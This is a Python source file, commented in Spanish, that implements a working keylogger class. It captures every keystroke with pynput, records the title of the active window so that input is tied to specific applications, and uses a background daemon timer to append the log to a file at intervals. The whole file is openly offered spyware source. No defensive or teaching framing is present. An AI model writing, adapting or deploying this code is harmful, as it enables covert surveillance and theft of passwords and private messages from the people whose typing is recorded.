import pynput.keyboard as keyboard
import pygetwindow as gw
import threading
import time
import os

class Keylogger:
    def __init__(self, intervalo_guardado, archivo_log):
        self.log = ""
        self.intervalo = intervalo_guardado
        self.archivo_log = archivo_log
        self.ventana_activa = ""

    def obtener_ventana(self):
        # Detecta qué tiene abierto el usuario (ej: "Gatitos - Google Chrome")
        try:
            ventana = gw.getActiveWindow()
            if ventana:
                return ventana.title
            return "Escritorio/Desconocido"
        except:
            return "Error al obtener ventana"

    def al_presionar(self, tecla):
        # Revisamos si cambió de ventana antes de anotar la tecla
        ventana_ahora = self.obtener_ventana()
        if ventana_ahora != self.ventana_activa:
            self.ventana_activa = ventana_ahora
            self.log += f"\n\n[VENTANA: {self.ventana_activa}]\n"

        # Formateamos la tecla
        try:
            self.log += str(tecla.char)
        except AttributeError:
            if tecla == keyboard.Key.space:
                self.log += " "
            elif tecla == keyboard.Key.enter:
                self.log += "[ENTER]\n"
            else:
                self.log += f" [{str(tecla)}] "

    def reporte_periodico(self):
        # Guarda lo acumulado en el archivo cada X segundos
        if self.log:
            with open(self.archivo_log, "a", encoding="utf-8") as f:
                f.write(self.log)
            self.log = "" # Limpiamos memoria
        
        # Se vuelve a llamar a sí mismo después del intervalo
        timer = threading.Timer(self.intervalo, self.reporte_periodico)
        timer.daemon = True # Esto hace que se cierre si el programa principal se cierra
        timer.start()

    def iniciar(self):
        # Lanzamos el guardado automático
        self.reporte_periodico()
        # Iniciamos el escucha del teclado
        with keyboard.Listener(on_press=self.al_presionar) as listener:
            listener.join()
